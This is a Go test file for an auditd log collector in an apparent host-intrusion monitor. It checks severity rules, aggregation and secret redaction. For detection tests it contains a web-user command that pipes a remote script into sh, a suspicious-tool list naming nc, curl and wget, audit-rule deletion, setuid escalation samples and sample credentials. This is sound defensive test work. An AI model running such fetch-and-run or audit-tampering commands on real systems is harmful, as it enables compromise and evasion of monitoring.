package collector

import (
	"context"
	"encoding/hex"
	"fmt"
	"path"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/andrastuff/sentinel-guard/internal/event"
)

const gs = "\x1d"

func hexOf(s string) string { return strings.ToUpper(hex.EncodeToString([]byte(s))) }

func newAudit(t *testing.T) *Audit {
	t.Helper()
	dir := t.TempDir()
	passwd := filepath.Join(dir, "passwd")
	writeFile(t, passwd, "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"+
		"agus:x:1001:1001::/home/agus:/bin/bash\ndeploy:x:1002:1002::/home/deploy:/bin/bash\n")
	return &Audit{
		Log: filepath.Join(dir, "audit.log"),
		KeySeverity: map[string]string{"www_exec": "exec", "net_tool": "info", "ssh_keys": "critical",
			"app_code": "warn", "audit_conf": "critical", "noise": "ignore"},
		WebUsers:   []string{"www-data"},
		PasswdPath: passwd,
		Allow:      []*regexp.Regexp{regexp.MustCompile(`^.*php.* .*artisan .*$`)},
		Suspicious: []string{"sh", "dash", "bash", "curl", "wget", "python3", "perl", "nc"},
		Interval:   time.Minute,
	}
}

// collectAudit memulai dari akhir log kosong, menambahkan baris, lalu Collect.
func collectAudit(t *testing.T, c *Audit, lines ...string) []Observation {
	t.Helper()
	writeFile(t, c.Log, "")
	_, state, err := c.Collect(context.Background(), "", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	appendFile(t, c.Log, strings.Join(lines, "\n")+"\n")
	obs, _, err := c.Collect(context.Background(), state, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	return obs
}

func hdr(typ string, serial int) string {
	return fmt.Sprintf("type=%s msg=audit(1796650081.562:%d): ", typ, serial)
}

// sysRec membuat record SYSCALL RAW; comm/exe/key sudah dalam bentuk log (dikutip, hex, atau (null)).
func sysRec(serial int, syscall, auid, uid, comm, exe, key string) string {
	return hdr("SYSCALL", serial) + fmt.Sprintf("arch=c000003e syscall=%s success=yes exit=0 a0=5563 a1=5563 a2=5563 a3=8 items=2 "+
		"ppid=816540 pid=816541 auid=%s uid=%s gid=%s euid=%s suid=%s fsuid=%s egid=%s sgid=%s fsgid=%s tty=(none) ses=2261 "+
		"comm=%s exe=%s subj=unconfined key=%s", syscall, auid, uid, uid, uid, uid, uid, uid, uid, uid, comm, exe, key)
}

// execEvent membuat kejadian execve RAW lengkap; argumen berspasi ditulis hex seperti auditd.
func execEvent(serial int, auid, uid, exe, key string, args ...string) []string {
	var ex strings.Builder
	fmt.Fprintf(&ex, "argc=%d", len(args))
	for i, a := range args {
		if strings.ContainsAny(a, " |'\"") {
			fmt.Fprintf(&ex, " a%d=%s", i, hexOf(a))
		} else {
			fmt.Fprintf(&ex, " a%d=%q", i, a)
		}
	}
	return []string{
		sysRec(serial, "59", auid, uid, fmt.Sprintf("%q", path.Base(exe)), fmt.Sprintf("%q", exe), fmt.Sprintf("%q", key)),
		hdr("EXECVE", serial) + ex.String(),
		hdr("CWD", serial) + `cwd="/var/www"`,
		hdr("PATH", serial) + fmt.Sprintf(`item=0 name=%q inode=786343 dev=103:03 mode=0100755 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL`, exe),
		hdr("PROCTITLE", serial) + "proctitle=" + hexOf(strings.Join(args, "\x00")),
		hdr("EOE", serial),
	}
}

func only(t *testing.T, obs []Observation) Observation {
	t.Helper()
	if len(obs) != 1 {
		for _, o := range obs {
			t.Logf("%s %s %q", o.RuleID, o.Severity, o.Title)
		}
		t.Fatalf("want 1 observation, got %d", len(obs))
	}
	return obs[0]
}

func TestAuditLaravelCronAllowedAndUnknownCommandInfo(t *testing.T) {
	c := newAudit(t)
	// Contoh nyata Ubuntu 22.04 log_format = ENRICHED.
	laravel := []string{
		`type=SYSCALL msg=audit(1796650081.562:162793): arch=c000003e syscall=59 success=yes exit=0 a0=556352073498 a1=556352073518 a2=556352073580 a3=8 items=3 ppid=816540 pid=816541 auid=33 uid=33 gid=33 euid=33 suid=33 fsuid=33 egid=33 sgid=33 fsgid=33 tty=(none) ses=2261 comm="php" exe="/usr/bin/php8.2" subj=unconfined key="www_exec"` + gs + `ARCH=x86_64 SYSCALL=execve AUID="www-data" UID="www-data" GID="www-data" EUID="www-data"`,
		`type=EXECVE msg=audit(1796650081.562:162793): argc=3 a0="/usr/bin/php" a1="/var/www/app/artisan" a2="schedule:run"`,
		`type=CWD msg=audit(1796650081.562:162793): cwd="/var/www"`,
		`type=PATH msg=audit(1796650081.562:162793): item=0 name="/usr/bin/php" inode=786343 dev=103:03 mode=0100755 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0` + gs + `OUID="root" OGID="root"`,
		`type=PROCTITLE msg=audit(1796650081.562:162793): proctitle=2F7573722F62696E2F706870002F7661722F7777772F6170702F6172746973616E007363686564756C653A72756E`,
		`type=EOE msg=audit(1796650081.562:162793): `,
	}
	if obs := collectAudit(t, c, laravel...); len(obs) != 0 {
		t.Fatalf("allowed artisan cron must not alert: %+v", obs)
	}
	o := only(t, collectAudit(t, c, execEvent(10, "33", "33", "/usr/bin/stty", "www_exec", "stty", "-a")...))
	if o.RuleID != "audit.web_exec" || o.Severity != event.Info || o.Attributes["cmdline"] != "stty -a" {
		t.Fatalf("got %s %s %v", o.RuleID, o.Severity, o.Attributes)
	}
}

func TestAuditWebRCE(t *testing.T) {
	c := newAudit(t)
	args := []string{"/usr/bin/dash", "-c", "curl http://x/s.sh | sh"}
	o := only(t, collectAudit(t, c, execEvent(20, auidUnset, "33", "/usr/bin/dash", "www_exec", args...)...))
	if o.RuleID != "audit.web_exec" || o.Severity != event.Critical {
		t.Fatalf("got %s %s %q", o.RuleID, o.Severity, o.Title)
	}
	if o.Attributes["cmdline"] != "/usr/bin/dash -c curl http://x/s.sh | sh" || o.Attributes["auid"] != "unset" || o.Attributes["actor"] != "www-data" {
		t.Fatalf("attrs %v", o.Attributes)
	}
	if o.Key != "audit.web_exec|www_exec|www-data|/usr/bin/dash" {
		t.Fatalf("key %q", o.Key)
	}

	o = only(t, collectAudit(t, c, execEvent(21, "33", "33", "/usr/bin/dash", "www_exec", args...)...))
	if o.RuleID != "audit.web_exec" || o.Severity != event.Warn || !strings.Contains(o.Title, "cron/login") {
		t.Fatalf("got %s %s %q", o.RuleID, o.Severity, o.Title)
	}
}

func TestAuditWebExecUnderOtherKey(t *testing.T) {
	c := newAudit(t)
	// -w /usr/bin/curl -p x -k net_tool menangkap curl sebelum aturan www_exec.
	o := only(t, collectAudit(t, c, execEvent(30, auidUnset, "33", "/usr/bin/curl", "net_tool", "curl", "-s", "http://203.0.113.5/x")...))
	if o.RuleID != "audit.web_exec" || o.Severity != event.Critical || o.Attributes["key"] != "net_tool" {
		t.Fatalf("got %s %s %v", o.RuleID, o.Severity, o.Attributes)
	}
	// user bukan web di bawah key exec -> info
	o = only(t, collectAudit(t, c, execEvent(31, "1001", "1001", "/usr/bin/curl", "www_exec", "curl", "-s", "http://example.test")...))
	if o.RuleID != "audit.www_exec" || o.Severity != event.Info {
		t.Fatalf("got %s %s %q", o.RuleID, o.Severity, o.Title)
	}
	// key ignore -> dilewati
	if obs := collectAudit(t, c, execEvent(32, "1001", "1001", "/usr/bin/ls", "noise", "ls")...); len(obs) != 0 {
		t.Fatalf("ignored key produced %+v", obs)
	}
}

func TestAuditFileWatchEnrichedAndRaw(t *testing.T) {
	c := newAudit(t)
	o := only(t, collectAudit(t, c,
		sysRec(40, "257", "1001", "0", `"vim"`, `"/usr/bin/vim.basic"`, `"ssh_keys"`)+gs+`ARCH=x86_64 SYSCALL=openat AUID="agus" UID="root" GID="root"`,
		hdr("CWD", 40)+`cwd="/root"`,
		hdr("PATH", 40)+`item=0 name="/root/.ssh/" inode=1 dev=103:03 mode=040700 ouid=0 ogid=0 rdev=00:00 nametype=PARENT`+gs+`OUID="root" OGID="root"`,
		hdr("PATH", 40)+`item=1 name="/root/.ssh/authorized_keys" inode=2 dev=103:03 mode=0100600 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL`+gs+`OUID="root" OGID="root"`,
		hdr("PROCTITLE", 40)+"proctitle="+hexOf("vim\x00/root/.ssh/authorized_keys"),
		hdr("EOE", 40),
	))
	if o.RuleID != "audit.ssh_keys" || o.Severity != event.Critical || o.Attributes["actor"] != "agus" || o.Attributes["uid"] != "root" {
		t.Fatalf("got %s %s %v", o.RuleID, o.Severity, o.Attributes)
	}
	if o.Title != "auditd ssh_keys: /root/.ssh/authorized_keys ditulis oleh agus lewat vim" {
		t.Fatalf("title %q", o.Title)
	}
	if p, _ := o.Attributes["paths"].([]string); len(p) != 1 || p[0] != "/root/.ssh/authorized_keys" {
		t.Fatalf("paths %v", o.Attributes["paths"])
	}
	if o.Attributes["cmdline"] != "vim /root/.ssh/authorized_keys" {
		t.Fatalf("cmdline %v", o.Attributes["cmdline"])
	}

	// RAW: nama dari /etc/passwd, path relatif digabung dengan CWD, key multi hex.
	o = only(t, collectAudit(t, c,
		sysRec(41, "263", "1001", "0", `"rm"`, `"/usr/bin/rm"`, hexOf("ssh_keys\x01persistence")),
		hdr("CWD", 41)+`cwd="/root/.ssh"`,
		hdr("PATH", 41)+`item=0 name="/root/.ssh" inode=1 dev=103:03 mode=040700 nametype=PARENT`,
		hdr("PATH", 41)+`item=1 name="authorized_keys" inode=2 dev=103:03 mode=0100600 nametype=DELETE`,
		hdr("EOE", 41),
	))
	if o.RuleID != "audit.ssh_keys" || o.Title != "auditd ssh_keys: /root/.ssh/authorized_keys dihapus oleh agus lewat rm" {
		t.Fatalf("got %s %q", o.RuleID, o.Title)
	}
}

func TestAuditAggregation(t *testing.T) {
	c := newAudit(t)
	var lines []string
	for i := 0; i < 50; i++ {
		lines = append(lines,
			sysRec(100+i, "257", "1002", "1002", `"rsync"`, `"/usr/bin/rsync"`, `"app_code"`),
			hdr("PATH", 100+i)+`item=0 name="/var/www/app/" nametype=PARENT`,
			hdr("PATH", 100+i)+fmt.Sprintf(`item=1 name="/var/www/app/f%d.php" nametype=CREATE`, i))
		if i%2 == 0 {
			lines = append(lines, hdr("EOE", 100+i)) // sisanya tanpa EOE: di-flush di akhir Collect
		}
	}
	o := only(t, collectAudit(t, c, lines...))
	if o.RuleID != "audit.app_code" || o.Severity != event.Warn || o.Attributes["count"] != 50 || o.Attributes["actor"] != "deploy" {
		t.Fatalf("got %s %s %v", o.RuleID, o.Severity, o.Attributes)
	}
	if p, _ := o.Attributes["paths"].([]string); len(p) != maxAuditSamples {
		t.Fatalf("paths %v", o.Attributes["paths"])
	}
	if !strings.HasSuffix(o.Title, "(50 kali)") {
		t.Fatalf("title %q", o.Title)
	}
}

func TestAuditOverflow(t *testing.T) {
	c := newAudit(t)
	var lines []string
	for i := 0; i < 250; i++ {
		lines = append(lines, sysRec(1000+i, "257", "1002", "1002", `"x"`, fmt.Sprintf(`"/usr/bin/p%d"`, i), `"app_code"`), hdr("EOE", 1000+i))
	}
	obs := collectAudit(t, c, lines...)
	if len(obs) != maxAuditObs {
		t.Fatalf("want %d observations, got %d", maxAuditObs, len(obs))
	}
	last := obs[len(obs)-1]
	if last.RuleID != "audit.overflow" || last.Severity != event.Warn || last.Attributes["dropped"] != 51 {
		t.Fatalf("got %s %v", last.RuleID, last.Attributes)
	}
}

func TestAuditAuditctlNoiseSkipped(t *testing.T) {
	c := newAudit(t)
	obs := collectAudit(t, c,
		// augenrules --load: setiap aturan menghasilkan CONFIG_CHANGE
		sysRec(50, "44", "0", "0", `"auditctl"`, `"/usr/sbin/auditctl"`, "(null)"),
		hdr("CONFIG_CHANGE", 50)+`auid=0 ses=3 subj=unconfined op=add_rule key="ssh_keys" list=4 res=1`+gs+`AUID="root"`,
		hdr("PROCTITLE", 50)+"proctitle="+hexOf("/sbin/auditctl\x00-R\x00/etc/audit/audit.rules"),
		hdr("EOE", 50),
		hdr("CONFIG_CHANGE", 51)+`auid=4294967295 ses=4294967295 subj=unconfined op=add_rule key="app_code" list=4 res=1`,
		sysRec(52, "257", "0", "0", `"auditctl"`, `"/sbin/auditctl"`, `"app_code"`),
		hdr("EOE", 52),
		// orang lain menghapus aturan audit_conf: tetap dilaporkan
		sysRec(53, "44", "1001", "0", `"auditctl"`, `"/usr/sbin/auditctl"`, "(null)")+gs+`ARCH=x86_64 SYSCALL=sendto AUID="agus" UID="root"`,
		hdr("CONFIG_CHANGE", 53)+`auid=1001 ses=9 subj=unconfined op=remove_rule key="audit_conf" list=4 res=1`+gs+`AUID="agus"`,
		hdr("EOE", 53),
		// record PAM tanpa SYSCALL/key
		`type=USER_START msg=audit(1796650090.001:54): pid=1 uid=0 auid=0 ses=1 subj=unconfined msg='op=PAM:session_open acct="root" exe="/usr/sbin/cron" hostname=? addr=? terminal=cron res=success'`+gs+`UID="root" AUID="root"`,
	)
	o := only(t, obs)
	if o.RuleID != "audit.audit_conf" || o.Severity != event.Critical || o.Attributes["actor"] != "agus" || !strings.Contains(o.Title, "remove_rule") {
		t.Fatalf("got %s %s %q %v", o.RuleID, o.Severity, o.Title, o.Attributes)
	}
}

func TestAuditHexDecoding(t *testing.T) {
	c := newAudit(t)
	c.KeySeverity["priv_exec"] = "warn"
	o := only(t, collectAudit(t, c,
		sysRec(60, "59", "1001", "0", `"ls"`, hexOf("/opt/my tools/ls"), `"priv_exec"`),
		hdr("EXECVE", 60)+`argc=3 a0="ls" a1=`+hexOf("-la /tmp")+` a2="x"`,
		hdr("PROCTITLE", 60)+"proctitle="+hexOf("ls\x00-la /tmp\x00x"),
		hdr("EOE", 60),
	))
	if o.RuleID != "audit.priv_exec" || o.Severity != event.Warn || o.Attributes["cmdline"] != "ls -la /tmp x" || o.Attributes["exe"] != "/opt/my tools/ls" {
		t.Fatalf("got %s %s %v", o.RuleID, o.Severity, o.Attributes)
	}
	if !strings.Contains(o.Title, "dijalankan oleh agus") {
		t.Fatalf("title %q", o.Title)
	}
	// tanpa EXECVE: cmdline dari PROCTITLE hex (NUL -> spasi)
	c.KeySeverity["cfg"] = "info"
	o = only(t, collectAudit(t, c,
		sysRec(61, "82", "1001", "1001", `"sed"`, `"/usr/bin/sed"`, `"cfg"`),
		hdr("PATH", 61)+`item=0 name="/etc/nginx/" nametype=PARENT`,
		hdr("PATH", 61)+`item=1 name="/etc/nginx/sedAbc12" nametype=DELETE`,
		hdr("PATH", 61)+`item=2 name="/etc/nginx/nginx.conf" nametype=CREATE`,
		hdr("PROCTITLE", 61)+"proctitle="+hexOf("sed\x00-i\x00s/a/b/\x00/etc/nginx/nginx.conf"),
		hdr("EOE", 61),
	))
	if o.Attributes["cmdline"] != "sed -i s/a/b/ /etc/nginx/nginx.conf" || !strings.Contains(o.Title, "/etc/nginx/nginx.conf diganti nama") {
		t.Fatalf("got %q %v", o.Title, o.Attributes)
	}
}

func TestAuditRedactsSecrets(t *testing.T) {
	c := newAudit(t)
	c.KeySeverity["vault"] = "warn"
	secret := "VAULT_TOKEN=hvs.CAESIabcdefgh12345 vault kv get"
	lines := []string{
		sysRec(70, "257", "1001", "0", `"vault"`, `"/usr/bin/vault"`, `"vault"`),
		hdr("PATH", 70) + `item=0 name="/root/.vault-token" nametype=NORMAL`,
		hdr("PROCTITLE", 70) + "proctitle=" + hexOf(strings.ReplaceAll("env "+secret+" secret/db", " ", "\x00")),
		hdr("EOE", 70),
	}
	lines = append(lines, execEvent(71, auidUnset, "33", "/usr/bin/bash", "www_exec", "bash", "-c", secret)...)
	obs := collectAudit(t, c, lines...)
	if len(obs) != 2 {
		t.Fatalf("got %d observations", len(obs))
	}
	for _, o := range obs {
		all := fmt.Sprintf("%s %s %v", o.Title, o.Key, o.Attributes)
		if strings.Contains(all, "CAESI") || strings.Contains(all, "abcdefgh12345") {
			t.Fatalf("secret leaked: %s", all)
		}
		if !strings.Contains(all, "VAULT_TOKEN=***") {
			t.Fatalf("expected redaction marker: %s", all)
		}
	}
}

func TestRedactSecrets(t *testing.T) {
	cases := map[string]string{
		"vault login hvs.CAESIabcdefgh12345":                                                        "hvs.CAESI",
		"curl -H Authorization: Bearer eyJhbGciOi.payload":                                          "eyJhbGciOi",
		"aws AKIAIOSFODNN7EXAMPLE":                                                                  "IOSFODNN7",
		"git clone https://ghp_abcdefghijklmnopqrstuvwxyz0123@github.com/x":                         "ghp_abcdef",
		"slack xoxb-1234-5678-abcdef":                                                               "1234-5678",
		"echo -----BEGIN OPENSSH PRIVATE KEY-----b3BlbnNzaC1rZXk -----END OPENSSH PRIVATE KEY-----": "b3BlbnNz",
		"psql postgres://app:S3cr3tPw@db/app":                                                       "S3cr3tPw",
		"PGPASSWORD=hunter2 psql":                                                                   "hunter2",
		"MYSQL_PWD=hunter3 mysql":                                                                   "hunter3",
		"aws_secret_access_key=wJalrXUtnFEMI aws s3 ls":                                             "wJalrXUtnFEMI",
	}
	for in, leak := range cases {
		if got := redactSecrets(in); strings.Contains(got, leak) {
			t.Errorf("redactSecrets(%q) = %q still contains %q", in, got, leak)
		}
	}
}

func TestAuditTailCursor(t *testing.T) {
	c := newAudit(t)
	writeFile(t, c.Log, strings.Join(execEvent(80, auidUnset, "33", "/usr/bin/curl", "www_exec", "curl", "http://x"), "\n")+"\n")
	obs, state, err := c.Collect(context.Background(), "", time.Now())
	if err != nil || len(obs) != 0 {
		t.Fatalf("first run must start at end of log: %v %v", obs, err)
	}
	appendFile(t, c.Log, strings.Join(execEvent(81, auidUnset, "33", "/usr/bin/wget", "www_exec", "wget", "http://y"), "\n")+"\n")
	obs, _, err = c.Collect(context.Background(), state, time.Now())
	if err != nil || len(obs) != 1 || obs[0].Attributes["exe"] != "/usr/bin/wget" {
		t.Fatalf("appended lines: %v %v", obs, err)
	}
	obs, _, err = c.Collect(context.Background(), c.FromStartState(), time.Now())
	if err != nil || len(obs) != 2 {
		t.Fatalf("from start: %v %v", obs, err)
	}
}

func TestAuditMalformedInputNoPanic(t *testing.T) {
	c := newAudit(t)
	sample := sysRec(90, "59", "33", "33", `"php"`, `"/usr/bin/php8.2"`, `"www_exec"`) + gs + `ARCH=x86_64 SYSCALL=execve AUID="www-data"`
	r := c.newRun()
	for i := 0; i <= len(sample); i++ {
		r.line(sample[:i])
		r.line(sample[i:])
	}
	for _, s := range []string{"", "=", "type=", "type=EOE msg=audit(1.1:1):", `type=EXECVE msg=audit(1.1:2): a=b a99999999999999999999=x a-1="y" a1[=z ="q" a2="unterminated`,
		`type=PATH msg=audit(1.1:3): name=ZZ nametype=`, "type=SYSCALL msg=audit(1.1:4): \x1d\x1d\x1d key=0", "garbage \xff\xfe"} {
		r.line(s)
	}
	r.flushAll()
	_ = r.observations()
	if len(r.pending) != 0 {
		t.Fatalf("pending not flushed: %d", len(r.pending))
	}
}

func TestAuditPendingBounded(t *testing.T) {
	c := newAudit(t)
	r := c.newRun()
	for i := 0; i < maxAuditPending*3; i++ {
		r.line(hdr("PATH", i) + `item=0 name="/x" nametype=NORMAL`)
		if len(r.pending) > maxAuditPending {
			t.Fatalf("pending grew to %d", len(r.pending))
		}
	}
	if len(r.order) > 4*maxAuditPending+1 {
		t.Fatalf("order grew to %d", len(r.order))
	}
}

func TestProgNames(t *testing.T) {
	for in, want := range map[string]string{"/usr/bin/python3.11": "python3", "/usr/bin/php8.2": "php", "perl5.34": "perl", "-bash": "bash"} {
		found := false
		for _, n := range progNames(in) {
			found = found || n == want
		}
		if !found {
			t.Errorf("progNames(%q) = %v, want to contain %q", in, progNames(in), want)
		}
	}
}

func TestAuditReadOnlyAuditctlIsInfo(t *testing.T) {
	c := newAudit(t)
	c.KeySeverity["audit_tools"] = "critical"
	o := only(t, collectAudit(t, c, append(execEvent(70, "1001", "0", "/usr/sbin/auditctl", "audit_tools", "auditctl", "-s"),
		execEvent(71, "1001", "0", "/usr/sbin/auditctl", "audit_tools", "auditctl", "-l")...)...))
	if o.Severity != event.Info {
		t.Fatalf("read-only auditctl: %s %q", o.Severity, o.Title)
	}
	o = only(t, collectAudit(t, c, append(execEvent(72, "1001", "0", "/usr/sbin/auditctl", "audit_tools", "auditctl", "-s"),
		execEvent(73, "1001", "0", "/usr/sbin/auditctl", "audit_tools", "auditctl", "-D")...)...))
	if o.Severity != event.Critical {
		t.Fatalf("auditctl -D must stay critical: %s %q", o.Severity, o.Title)
	}
}

func TestAuditRoutineWebSetuidDemotedAndRealSetuidCritical(t *testing.T) {
	c := newAudit(t)
	c.KeySeverity["www_setuid"] = "critical"

	// Kasus 1: php-fpm8.2 non-root memanggil setuid(33) (a0=21 hex) -> harus diturunkan ke Info.
	routine := strings.Replace(sysRec(80, "105", "4294967295", "33", `"php-fpm8.2"`, `"/usr/sbin/php-fpm8.2"`, `"www_setuid"`),
		"a0=5563", "a0=21", 1) + "\n" + hdr("EOE", 80)
	o := only(t, collectAudit(t, c, routine))
	if o.Severity != event.Info {
		t.Fatalf("routine php-fpm non-root setuid must be info: got %s (%s)", o.Severity, o.Title)
	}

	// Kasus 2: eskalasi ke root (a0=0) -> harus tetap Critical.
	escalate := strings.Replace(sysRec(81, "105", "4294967295", "33", `"php-fpm8.2"`, `"/usr/sbin/php-fpm8.2"`, `"www_setuid"`),
		"a0=5563", "a0=0", 1) + "\n" + hdr("EOE", 81)
	o = only(t, collectAudit(t, c, escalate))
	if o.Severity != event.Critical {
		t.Fatalf("setuid(0) must stay critical: got %s (%s)", o.Severity, o.Title)
	}

	// Kasus 3: biner asing (/tmp/.pwn) -> harus tetap Critical meski a0 non-zero.
	rogue := strings.Replace(sysRec(82, "105", "4294967295", "33", `".pwn"`, `"/tmp/.pwn"`, `"www_setuid"`),
		"a0=5563", "a0=21", 1) + "\n" + hdr("EOE", 82)
	o = only(t, collectAudit(t, c, rogue))
	if o.Severity != event.Critical {
		t.Fatalf("unknown binary setuid must stay critical: got %s (%s)", o.Severity, o.Title)
	}

	// Kasus 4: supervisord (comm=supervisord, exe=/usr/bin/python3.10 atau "(deleted)") memanggil setuid(33) -> Info.
	for idx, exe := range []string{"/usr/bin/python3.10", "/usr/bin/python3.10 (deleted)"} {
		seq := 83 + idx
		sup := strings.Replace(sysRec(seq, "105", "4294967295", "33", `"supervisord"`, exe, `"www_setuid"`),
			"a0=5563", "a0=21", 1) + "\n" + hdr("EOE", seq)
		o = only(t, collectAudit(t, c, sup))
		if o.Severity != event.Info {
			t.Fatalf("supervisord non-root setuid (%s) must be info: got %s (%s)", exe, o.Severity, o.Title)
		}
	}

	// Kasus 5: supervisord eskalasi ke root (a0=0) & python3 sembarang (comm bukan supervisord) -> tetap Critical.
	supEsc := strings.Replace(sysRec(85, "105", "4294967295", "33", `"supervisord"`, `/usr/bin/python3.10`, `"www_setuid"`),
		"a0=5563", "a0=0", 1) + "\n" + hdr("EOE", 85)
	if o = only(t, collectAudit(t, c, supEsc)); o.Severity != event.Critical {
		t.Fatalf("supervisord setuid(0) must stay critical: got %s", o.Severity)
	}
	py := strings.Replace(sysRec(86, "105", "4294967295", "33", `"python3.10"`, `/usr/bin/python3.10`, `"www_setuid"`),
		"a0=5563", "a0=21", 1) + "\n" + hdr("EOE", 86)
	if o = only(t, collectAudit(t, c, py)); o.Severity != event.Critical {
		t.Fatalf("arbitrary python setuid must stay critical: got %s", o.Severity)
	}
}
